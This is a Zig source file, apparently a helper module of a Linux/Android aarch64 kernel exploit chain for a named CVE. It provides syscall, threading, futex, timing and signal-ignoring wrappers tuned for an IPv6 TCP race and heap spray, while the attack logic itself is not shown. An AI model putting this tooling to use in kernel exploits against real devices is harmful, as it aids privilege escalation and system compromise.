//! Thin aarch64 Linux syscall layer for the CVE-2026-143204 chain.
//!
//! Complements sys.zig with the socket / thread / futex / clock primitives
//! the IPv6 TCP race and heap spray need.  Built on `std.os.linux` /
//! `std.posix` wrappers (a raw syscall is kept only where the standard
//! library offers no wrapper).  Fallible wrappers return `SysError!T`;
//! timeouts are `error.TimedOut`; absent values are optionals.

const std = @import("std");
const linux = std.os.linux;
const errno = @import("errno.zig");

pub const SysError = errno.SysError;

/// Outcome of one exploit stage (leak / final phase).
pub const Outcome = enum { ok, miss, fatal };

// ---- socket constants ----------------------------------------------------
pub const AF_INET: u32 = 2;
pub const AF_INET6: u32 = 10;
pub const AF_UNSPEC: u16 = 0;
pub const SOCK_STREAM: u32 = 1;
pub const SOCK_NONBLOCK: u32 = 0x800;
pub const SOCK_CLOEXEC: u32 = 0x80000;
pub const SOL_SOCKET: u32 = 1;
pub const IPPROTO_IP: u32 = 0;
pub const IPPROTO_TCP: u32 = 6;
pub const IPPROTO_IPV6: u32 = 41;

pub const SO_REUSEADDR: u32 = 2;
pub const SO_ERROR: u32 = 4;
pub const SO_LINGER: u32 = 13;
pub const SO_ATTACH_FILTER: u32 = 26;
pub const SO_DETACH_FILTER: u32 = 27;
pub const SO_MEMINFO: u32 = 55;
pub const TCP_NODELAY: u32 = 1;
pub const TCP_DEFER_ACCEPT: u32 = 9;
pub const TCP_INFO: u32 = 11;
pub const TCP_USER_TIMEOUT: u32 = 18;
pub const IPV6_V6ONLY: u32 = 26;
pub const IPV6_MINHOPCOUNT: u32 = 73;
pub const IP_MINTTL: u32 = 21;

pub const MSG_DONTWAIT: u32 = 0x40;
pub const MSG_NOSIGNAL: u32 = 0x4000;
pub const MSG_PEEK: u32 = 0x2;

pub const O_CLOEXEC: u32 = 0x80000;
pub const RLIMIT_NOFILE: u32 = 7;

// ---- sockaddr shapes -----------------------------------------------------

pub const SockaddrIn = extern struct {
    family: u16,
    port: u16, // network order
    addr: u32, // network order (127.0.0.1 == 0x0100007f little endian memory)
    zero: [8]u8 = @splat(0),
};

pub const SockaddrIn6 = extern struct {
    family: u16,
    port: u16, // network order
    flowinfo: u32 = 0,
    addr: [16]u8,
    scope_id: u32 = 0,
};

pub const Sockaddr = extern struct {
    family: u16,
    data: [14]u8,
};

pub const Linger = extern struct {
    onoff: i32,
    linger: i32,
};

pub const PollFd = extern struct {
    fd: i32,
    events: i16,
    revents: i16,
};

pub const POLLIN: i16 = 0x1;
pub const POLLOUT: i16 = 0x4;

pub const Timespec = extern struct { sec: i64, nsec: i64 };
pub const RLimit = extern struct { cur: u64, max: u64 };

// ---- wrappers ------------------------------------------------------------

pub fn socket(domain: u32, ty: u32, proto: u32) SysError!i32 {
    return @intCast(try errno.check(linux.socket(domain, ty, proto)));
}

pub fn bind(fd: i32, addr: *const anyopaque, len: u32) SysError!void {
    _ = try errno.check(linux.bind(fd, @ptrCast(@alignCast(addr)), len));
}

pub fn listen(fd: i32, backlog: u32) SysError!void {
    _ = try errno.check(linux.listen(fd, backlog));
}

pub fn accept4(fd: i32, flags: u32) SysError!i32 {
    return @intCast(try errno.check(linux.accept4(fd, null, null, flags)));
}

pub fn connect(fd: i32, addr: *const anyopaque, len: u32) SysError!void {
    _ = try errno.check(linux.connect(fd, @ptrCast(@alignCast(addr)), len));
}

pub fn getsockname(fd: i32, addr: *anyopaque, len: *u32) SysError!void {
    _ = try errno.check(linux.getsockname(fd, @ptrCast(@alignCast(addr)), len));
}

pub fn getsockopt(fd: i32, level: u32, opt: u32, val: *anyopaque, len: *u32) SysError!void {
    _ = try errno.check(linux.getsockopt(fd, @intCast(level), opt, @ptrCast(val), len));
}

pub fn setsockopt(fd: i32, level: u32, opt: u32, val: *const anyopaque, len: u32) SysError!void {
    _ = try errno.check(linux.setsockopt(fd, @intCast(level), opt, @ptrCast(val), len));
}

pub fn sendto(fd: i32, buf: []const u8, flags: u32) SysError!usize {
    return errno.check(linux.sendto(fd, buf.ptr, buf.len, flags, null, 0));
}

pub fn recvfrom(fd: i32, buf: []u8, flags: u32) SysError!usize {
    return errno.check(linux.recvfrom(fd, buf.ptr, buf.len, flags, null, null));
}

pub fn getuid() u32 {
    return linux.getuid();
}

pub fn getPipeSize(fd: i32) SysError!i32 {
    return @intCast(try errno.check(linux.fcntl(fd, 1032, 0))); // F_GETPIPE_SZ
}

pub fn setPipeSize(fd: i32, size: u32) SysError!i32 {
    return @intCast(try errno.check(linux.fcntl(fd, 1031, size))); // F_SETPIPE_SZ
}

pub fn fionread(fd: i32) SysError!i32 {
    var v: i32 = 0;
    _ = try errno.check(linux.ioctl(fd, 0x541B, @intFromPtr(&v))); // FIONREAD
    return v;
}

pub fn getRlimit(resource: u32) SysError!RLimit {
    var lim: linux.rlimit = undefined;
    _ = try errno.check(linux.getrlimit(@enumFromInt(resource), &lim));
    return .{ .cur = lim.cur, .max = lim.max };
}

pub fn setRlimit(resource: u32, lim: RLimit) SysError!void {
    var rl = linux.rlimit{ .cur = lim.cur, .max = lim.max };
    _ = try errno.check(linux.setrlimit(@enumFromInt(resource), &rl));
}

pub fn schedYield() void {
    _ = linux.sched_yield();
}

pub fn setAffinity(cpu: u32) SysError!void {
    var set: linux.cpu_set_t = @splat(0);
    set[0] = @as(u64, 1) << @intCast(cpu & 63);
    linux.sched_setaffinity(0, &set) catch return error.Unexpected;
}

pub fn getAffinity() SysError!u64 {
    const set = std.posix.sched_getaffinity(0) catch |err| switch (err) {
        error.PermissionDenied => return error.PermissionDenied,
        else => return error.Unexpected,
    };
    return set[0];
}

/// ppoll on a single fd.  `true` = ready, `false` = timeout.
pub fn pollFd(fd: i32, events: i16, timeout_ms: i32) SysError!bool {
    var pfds = [1]linux.pollfd{.{ .fd = fd, .events = events, .revents = 0 }};
    var ts = linux.timespec{
        .sec = @divTrunc(@as(i64, timeout_ms), 1000),
        .nsec = @mod(@as(i64, timeout_ms), 1000) * 1_000_000,
    };
    const r = try errno.check(linux.ppoll(&pfds, 1, &ts, null));
    return r > 0;
}

const FUTEX_WAIT_OP: linux.FUTEX_OP = .{ .cmd = .WAIT, .private = true };
const FUTEX_WAKE_OP: linux.FUTEX_OP = .{ .cmd = .WAKE, .private = true };

/// futex wait; timeout is 10 ms, matching the reference helper.
pub fn futexWait(word: *u32, expected: u32) void {
    var ts = linux.timespec{ .sec = 0, .nsec = 10_000_000 };
    _ = linux.futex(@ptrCast(word), FUTEX_WAIT_OP, expected, .{ .timeout = &ts }, null, 0);
}

pub fn futexWake(word: *u32) void {
    _ = linux.futex(@ptrCast(word), FUTEX_WAKE_OP, 0x7fffffff, .{ .val2 = 0 }, null, 0);
}

/// Block until `word` changes (no timeout: no periodic timer wakeups).
/// May return early on EINTR/EAGAIN; callers loop.
pub fn futexWaitInfinite(word: *u32, expected: u32) void {
    _ = linux.futex(@ptrCast(word), FUTEX_WAIT_OP, expected, .{ .timeout = null }, null, 0);
}

// ---- threads -------------------------------------------------------------

pub const CLONE_VM: u32 = 0x100;
pub const CLONE_FS: u32 = 0x200;
pub const CLONE_FILES: u32 = 0x400;
pub const CLONE_SIGHAND: u32 = 0x800;
pub const CLONE_THREAD: u32 = 0x10000;
pub const CLONE_SYSVSEM: u32 = 0x40000;
pub const CLONE_CHILD_CLEARTID: u32 = 0x00200000;
pub const CLONE_CHILD_SETTID: u32 = 0x01000000;
pub const THREAD_FLAGS: u32 = CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND | CLONE_THREAD | CLONE_SYSVSEM | CLONE_CHILD_CLEARTID | CLONE_CHILD_SETTID;

const THREAD_STACK: usize = 512 * 1024;

pub const Thread = struct {
    tid: i32,
    stack: [*]u8,
    size: usize,
    /// Address the kernel clears and futex-wakes on thread exit
    /// (CLONE_CHILD_CLEARTID).  Lives in the first word of the stack
    /// mapping so it stays valid until join() unmaps the stack.
    ctid: *i32,
};

fn unmapRaw(addr: usize, size: usize) void {
    const p: [*]align(std.heap.page_size_min) u8 = @ptrFromInt(addr);
    std.posix.munmap(p[0..size]);
}

/// Spawn a thread running `func(arg)`.  The caller must `join` the handle
/// before the thread's argument structure goes out of scope.
pub fn spawn(func: *const fn (usize) callconv(.c) u8, arg: usize) SysError!Thread {
    const stack_addr = try errno.check(linux.mmap(
        null,
        THREAD_STACK,
        .{ .READ = true, .WRITE = true },
        .{ .TYPE = .PRIVATE, .ANONYMOUS = true },
        -1,
        0,
    ));
    const base: [*]u8 = @ptrFromInt(stack_addr);
    const ctid: *i32 = @ptrCast(@alignCast(base));
    // Non-zero sentinel until the kernel stores the tid (CLONE_CHILD_SETTID)
    // and later clears it on exit (CLONE_CHILD_CLEARTID); prevents join from
    // treating an uninitialised 0 as "already exited".
    ctid.* = 1;
    const r = linux.clone(func, stack_addr + THREAD_STACK, THREAD_FLAGS, arg, null, 0, ctid);
    const tid = errno.check(r) catch |err| {
        unmapRaw(stack_addr, THREAD_STACK);
        return err;
    };
    return .{ .tid = @intCast(tid), .stack = base, .size = THREAD_STACK, .ctid = ctid };
}

pub const JoinError = error{Timeout};

/// Wait until the thread exits (its ctid word is cleared by the kernel on
/// exit), then release its stack.  On timeout the stack is kept alive.
/// FUTEX_WAIT must compare against the *current* ctid (the child tid while
/// running); waiting on 0 returns EAGAIN immediately and used to make join
/// give up after 200 syscalls while the thread was still running.
pub fn join(t: Thread, timeout_ms: i64) JoinError!void {
    const w: *u32 = @ptrCast(@alignCast(t.ctid));
    const deadline = nowMs() + timeout_ms;
    while (true) {
        const cur = @atomicLoad(i32, t.ctid, .acquire);
        if (cur == 0) break;
        if (nowMs() >= deadline) return error.Timeout;
        futexWait(w, @intCast(cur));
    }
    unmapRaw(@intFromPtr(t.stack), t.size);
}

// ---- tiny atomics helpers ------------------------------------------------

pub fn load32(p: *u32) u32 {
    return @atomicLoad(u32, p, .acquire);
}
pub fn store32(p: *u32, v: u32) void {
    @atomicStore(u32, p, v, .release);
}

/// Global watchdog deadline (CLOCK_MONOTONIC ms); null disables.
pub var deadline_ms: ?i64 = null;

pub fn nowMs() i64 {
    var ts: linux.timespec = undefined;
    _ = linux.clock_gettime(.MONOTONIC, &ts);
    return @as(i64, @intCast(ts.sec)) * 1000 + @divTrunc(@as(i64, @intCast(ts.nsec)), 1_000_000);
}

// ---- fast monotonic clock ------------------------------------------------
// The bare-syscall build has no vDSO: clock_gettime() costs a syscall
// (~1 us), which shifts the race windows.  The arm64 generic counter
// (cntvct_el0) is readable from EL0 and costs a few cycles.  Calibrate once.

var g_fast_ok: bool = false;
var g_fast_freq: u64 = 0;
var g_fast_base_ticks: u64 = 0;
var g_fast_base_ns: u64 = 0;

fn readCntvct() u64 {
    return asm volatile ("mrs %[v], cntvct_el0"
        : [v] "=r" (-> u64),
    );
}

fn slowNowNs() u64 {
    var ts: linux.timespec = undefined;
    _ = linux.clock_gettime(.MONOTONIC, &ts);
    return @as(u64, @intCast(ts.sec)) * 1_000_000_000 + @as(u64, @intCast(ts.nsec));
}

/// Calibrate the counter (~20 ms).  Safe to call once at process start.
pub fn initFastClock() void {
    const t0 = readCntvct();
    const n0 = slowNowNs();
    var ts = linux.timespec{ .sec = 0, .nsec = 20_000_000 };
    _ = linux.nanosleep(&ts, null);
    const t1 = readCntvct();
    const n1 = slowNowNs();
    const dt = t1 -% t0;
    const dn = if (n1 > n0) n1 - n0 else 0;
    if (dt == 0 or dn < 5_000_000) return;
    const freq: u64 = @intCast((@as(u128, dt) * 1_000_000_000) / dn);
    if (freq < 100_000 or freq > 1_000_000_000) return;
    g_fast_freq = freq;
    g_fast_base_ticks = t1;
    g_fast_base_ns = n1;
    g_fast_ok = true;
}

/// Fast monotonic nanoseconds (falls back to clock_gettime if calibration
/// failed).
pub fn fastNowNs() u64 {
    if (!g_fast_ok) return slowNowNs();
    const t = readCntvct();
    const d = t -% g_fast_base_ticks;
    const q = d / g_fast_freq;
    const r = d % g_fast_freq;
    return g_fast_base_ns +% q * 1_000_000_000 +% (r * 1_000_000_000) / g_fast_freq;
}

/// Ignore termination signals for the lifetime of the process (reference
/// full_emit_flag_and_pause does the same before its infinite pause).
/// Once a morph happened the process owns hazard descriptors; an accidental
/// SIGHUP/SIGTERM (adb session teardown, shell timeout, ...) would terminate
/// it, close those fds and turn a retained hazard into a kernel panic.
pub fn ignoreFatalSignals() void {
    var act: linux.Sigaction = undefined;
    @memset(std.mem.asBytes(&act), 0);
    act.handler.handler = linux.SIG.IGN;
    act.flags = 0;
    const sigs = [_]linux.SIG{ .HUP, .INT, .QUIT, .USR1, .USR2, .PIPE, .ALRM, .TERM };
    for (sigs) |sig| _ = linux.sigaction(sig, &act, null);
}

pub fn expired() bool {
    const dl = deadline_ms orelse return false;
    return nowMs() >= dl;
}
